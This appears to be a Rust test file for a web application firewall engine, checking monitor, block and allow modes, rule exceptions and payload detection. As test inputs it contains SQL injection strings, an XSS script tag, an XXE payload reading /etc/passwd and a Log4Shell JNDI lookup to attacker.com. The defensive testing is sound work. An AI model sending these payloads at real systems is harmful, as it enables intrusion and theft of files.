use super::*;

#[test]
fn monitor_mode_does_not_block() {
    let cfg = WafEngineConfig {
        mode: WafMode::Monitor,
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
    assert_eq!(v.action, WafAction::Monitor);
    assert!(v.score > 0);
    // The score path asked to block; the site mode downgraded it. The
    // suppression is recorded instead of being silently swallowed, as one
    // trailing, machine-readable phrase (docs/api.md quotes it verbatim).
    assert!(
        v.details.ends_with(
            "downgraded=true would_enforce=block cause=site-mode-monitor"
        ),
        "{}",
        v.details
    );
}

#[test]
fn monitor_mode_keeps_the_rule_action_visible() {
    let custom = CompiledRule::compile(
        "BLOCK-SECRET",
        "block /secret",
        r#"http.request.uri.path starts_with "/secret""#,
        RuleAction::Block,
        5,
        vec!["custom".into()],
    )
    .unwrap();
    let r = req("GET", "/secret/data", "");

    // Monitor semantics are unchanged — the request goes through …
    let monitor = WafEngineConfig {
        mode: WafMode::Monitor,
        rules: vec![custom.clone()],
        ..Default::default()
    };
    let v = WafEngine::new(&monitor).inspect(&r);
    assert_eq!(v.action, WafAction::Monitor);
    // … while the event says a block rule was suppressed by the site mode,
    // and keeps the action the rule was configured with.
    assert!(v.details.contains("rule_action=block"), "{}", v.details);
    assert!(v.details.contains("downgraded=true"), "{}", v.details);
    assert!(v.details.contains("would_enforce=block"), "{}", v.details);
    assert!(
        v.details.contains("cause=site-mode-monitor"),
        "{}",
        v.details
    );

    // Block mode enforces and has nothing to downgrade.
    let blocking = WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    };
    let v = WafEngine::new(&blocking).inspect(&r);
    assert_eq!(v.action, WafAction::Block);
    assert!(v.details.contains("rule_action=block"), "{}", v.details);
    assert!(!v.details.contains("downgraded=true"), "{}", v.details);
}

#[test]
fn monitor_mode_marks_a_downgraded_challenge() {
    let custom = CompiledRule::compile(
        "CHALLENGE-SECRET",
        "challenge /secret",
        r#"http.request.uri.path starts_with "/secret""#,
        RuleAction::Challenge,
        4,
        vec![],
    )
    .unwrap();
    let cfg = WafEngineConfig {
        mode: WafMode::Monitor,
        rules: vec![custom],
        ..Default::default()
    };
    let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
    assert_eq!(v.action, WafAction::Monitor);
    assert!(v.details.contains("rule_action=challenge"), "{}", v.details);
    assert!(
        v.details.contains("would_enforce=challenge"),
        "{}",
        v.details
    );
}

#[test]
fn off_mode_skips_everything() {
    let cfg = WafEngineConfig {
        mode: WafMode::Off,
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
    assert_eq!(v.action, WafAction::Pass);
    assert_eq!(v.score, 0);
}

#[test]
fn allow_rule_short_circuits() {
    let custom = CompiledRule::compile(
        "ALLOW-HEALTH",
        "allow health checks",
        r#"http.request.uri.path eq "/healthz""#,
        RuleAction::Allow,
        1,
        vec!["allow".into()],
    )
    .unwrap();
    let cfg = WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let v = e.inspect(&req("GET", "/healthz", "id=1' OR 1=1 --"));
    assert_eq!(v.action, WafAction::Pass);
}

#[test]
fn block_rule_on_path() {
    let custom = CompiledRule::compile(
        "BLOCK-SECRET",
        "block /secret",
        r#"http.request.uri.path starts_with "/secret""#,
        RuleAction::Block,
        5,
        vec!["custom".into()],
    )
    .unwrap();
    let cfg = WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let v = e.inspect(&req("GET", "/secret/data", ""));
    assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    assert!(v.matched_rules.contains(&"BLOCK-SECRET".to_string()));
}

#[test]
fn compile_keeps_a_shared_rule_id() {
    // The control plane's per-site rule bundle owns one `Arc<str>` per
    // id/name; compilation must keep the pointer instead of copying the
    // string, so a site's engine and its cache entry share the bytes.
    let id: std::sync::Arc<str> = std::sync::Arc::from("SHARED-1");
    let rule = CompiledRule::compile(
        std::sync::Arc::clone(&id),
        "shared name",
        r#"http.request.uri.path eq "/x""#,
        RuleAction::Block,
        3,
        Vec::new(),
    )
    .unwrap();
    assert!(std::sync::Arc::ptr_eq(&rule.id, &id));
}

#[test]
fn rule_name_lookup_covers_custom_rules_only() {
    let custom = CompiledRule::compile(
        "CUSTOM-NAME",
        "custom display name",
        r#"http.request.uri.path starts_with "/x""#,
        RuleAction::Block,
        3,
        Vec::new(),
    )
    .unwrap();
    let e = WafEngine::new(&WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    });
    assert_eq!(e.rule_name("CUSTOM-NAME"), Some("custom display name"));
    // Managed rules are excluded: the plugin's old per-site name map only
    // covered custom rules, so a managed-rule event carries no name.
    assert_eq!(e.rule_name("PINGWAF-1001"), None);
    assert_eq!(e.rule_name("missing"), None);
}

/// L3-006: when a custom rule enforces the block, `enforced_rule_id`
/// names that rule even though `matched_rules` leads with detection
/// signatures; a monitor downgrade clears it.
#[test]
fn enforced_rule_id_names_the_enforcing_rule() {
    let detector = CompiledRule::compile(
        "PINGWAF-1051",
        "long uri",
        r#"http.request.uri.path starts_with "/long""#,
        RuleAction::Log,
        3,
        vec!["managed".into()],
    )
    .unwrap();
    let blocker = CompiledRule::compile(
        "59cee22a-enforce",
        "block long uri",
        r#"http.request.uri.path starts_with "/long""#,
        RuleAction::Block,
        3,
        vec!["custom".into()],
    )
    .unwrap();
    let cfg = WafEngineConfig {
        rules: vec![detector, blocker],
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let v = e.inspect(&req("GET", "/long/uri", ""));
    assert_eq!(v.action, WafAction::Block);
    assert!(v.matched_rules.contains(&"PINGWAF-1051".to_string()));
    assert_eq!(
        v.enforced_rule_id.as_deref(),
        Some("59cee22a-enforce"),
        "details: {}",
        v.details
    );
}

#[test]
fn rule_exception_only_skips_the_target_for_matching_requests() {
    use crate::rules::expression::parse_expression;
    let rule = |id, expression| {
        CompiledRule::compile(
            id,
            id,
            expression,
            RuleAction::Block,
            3,
            Vec::new(),
        )
        .unwrap()
    };
    let engine = WafEngine::new(&WafEngineConfig {
        rules: vec![
            rule("target", r#"http.request.uri.path starts_with "/sample""#),
            rule("other", r#"http.request.uri.query eq "mode=other""#),
        ],
        rule_exceptions: HashMap::from([(
            "target".to_string(),
            vec![parse_expression(
                r#"http.request.uri.path eq "/sample" and http.request.method eq "GET""#,
            ).unwrap()],
        )]),
        enable_managed_rules: false,
        ..Default::default()
    });

    assert_eq!(
        engine.inspect(&req("GET", "/sample", "")).action,
        WafAction::Pass
    );
    assert_eq!(
        engine
            .inspect(&req("POST", "/sample", ""))
            .enforced_rule_id
            .as_deref(),
        Some("target"),
    );
    assert_eq!(
        engine
            .inspect(&req("GET", "/sample", "mode=other"))
            .enforced_rule_id
            .as_deref(),
        Some("other"),
    );
}

#[test]
fn rule_exception_can_target_a_managed_rule() {
    use crate::rules::expression::parse_expression;
    let engine = WafEngine::new(&WafEngineConfig {
        enable_managed_rules: true,
        rule_exceptions: HashMap::from([(
            "PINGWAF-1010".to_string(),
            vec![parse_expression(r#"http.request.uri.path eq "/sample""#)
                .unwrap()],
        )]),
        ..Default::default()
    });
    let mut request = req("GET", "/sample", "");
    request.headers[0].1 = "sqlmap".into();
    assert_eq!(engine.inspect(&request).action, WafAction::Pass);
    request.path = "/other".into();
    assert_eq!(
        engine.inspect(&request).enforced_rule_id.as_deref(),
        Some("PINGWAF-1010"),
    );
}

#[test]
fn custom_rule_monitor_mode_downgrades_block() {
    let custom = CompiledRule::compile(
        "BLOCK-SECRET",
        "block /secret",
        r#"http.request.uri.path starts_with "/secret""#,
        RuleAction::Block,
        5,
        vec!["custom".into()],
    )
    .unwrap();

    // Without the per-rule monitor switch the custom rule enforces.
    let cfg = WafEngineConfig {
        rules: vec![custom.clone()],
        ..Default::default()
    };
    let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
    assert_eq!(v.action, WafAction::Block);

    // With the monitor switch the hit is still detected and scored, but
    // the rule's own action never enforces.
    let cfg = WafEngineConfig {
        rules: vec![custom],
        monitor_custom_rules: ["BLOCK-SECRET".to_string()]
            .into_iter()
            .collect(),
        ..Default::default()
    };
    let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
    assert_eq!(v.action, WafAction::Monitor);
    assert!(v.matched_rules.contains(&"BLOCK-SECRET".to_string()));
    assert!(v.details.contains("[monitored]"));
    assert!(v.breakdown.total > 0);
}

#[test]
fn cidr_rule_matches_internal_ip() {
    let custom = CompiledRule::compile(
        "ALLOW-INTERNAL",
        "allow internal",
        "ip.src in {10.0.0.0/8}",
        RuleAction::Allow,
        1,
        vec![],
    )
    .unwrap();
    let cfg = WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    };
    let e = WafEngine::new(&cfg);
    let mut r = req("GET", "/api", "id=1' OR 1=1 --");
    r.client_ip = "10.1.2.3".into();
    let v = e.inspect(&r);
    assert_eq!(v.action, WafAction::Pass);
}

#[test]
fn body_payload_detected() {
    let e = engine();
    let mut r = req("POST", "/api/comment", "");
    r.headers.push((
        "Content-Type".into(),
        "application/x-www-form-urlencoded".into(),
    ));
    r.body = Some(bytes::Bytes::from(
        b"comment=<script>alert(1)</script>&author=bob".to_vec(),
    ));
    let v = e.inspect(&r);
    assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
}

#[test]
fn hot_reload_rules() {
    let mut e = engine();
    let initial = e.rule_count();
    let custom = CompiledRule::compile(
        "CUSTOM-1",
        "custom",
        r#"http.host eq "blocked.com""#,
        RuleAction::Block,
        4,
        vec![],
    )
    .unwrap();
    e.update_rules(vec![custom]);
    // Managed rules preserved, plus one custom.
    assert_eq!(e.rule_count(), initial + 1);
}

#[test]
fn http2_authority_only_host_reaches_waf_rules() {
    // HTTP/2 carries the host in the URI authority, not in the ordinary
    // header list. The site router resolves it; the WAF must use that
    // effective host instead of only scanning headers.
    let custom = CompiledRule::compile(
        "SSRF-EXEMPT",
        "exempt subscription endpoint",
        r#"http.host eq "api.example.com" and http.request.method eq "GET" and http.request.uri.path eq "/v1/subscribe""#,
        RuleAction::Block,
        1,
        vec![],
    )
    .unwrap();
    let e = WafEngine::new(&WafEngineConfig {
        rules: vec![custom],
        ..Default::default()
    });

    let mut r = req("GET", "/v1/subscribe", "");
    r.host = "api.example.com".into();
    r.headers.clear();
    r.protocol = "HTTP/2.0".into();
    let v = e.inspect(&r);
    assert!(
        matches!(v.action, WafAction::Block),
        "authority-only host did not match: {v:?}"
    );

    let mut wrong_path = r.clone();
    wrong_path.path = "/v1/other".into();
    assert_eq!(e.inspect(&wrong_path).action, WafAction::Pass);

    let mut wrong_method = r.clone();
    wrong_method.method = "POST".into();
    assert_eq!(e.inspect(&wrong_method).action, WafAction::Pass);
}

#[test]
fn log4shell_in_user_agent_blocked() {
    let e = engine();
    let mut r = req("GET", "/", "");
    r.headers
        .push(("User-Agent".into(), "${jndi:ldap://attacker.com/x}".into()));
    let v = e.inspect(&r);
    assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
}

#[test]
fn xxe_in_body_blocked() {
    let e = engine();
    let mut r = req("POST", "/api/xml", "");
    r.body = Some(bytes::Bytes::from(
        br#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#
            .to_vec(),
    ));
    let v = e.inspect(&r);
    assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
}

#[test]
fn verdict_breakdown_populated() {
    let e = engine();
    let v = e.inspect(&req("GET", "/api/users", "id=1' UNION SELECT 1,2,3 --"));
    assert!(v.breakdown.total > 0);
    assert!(v.breakdown.sqli_score > 0);
    assert!(!matches!(v.breakdown.overall_class, ScoreClass::Clean));
}
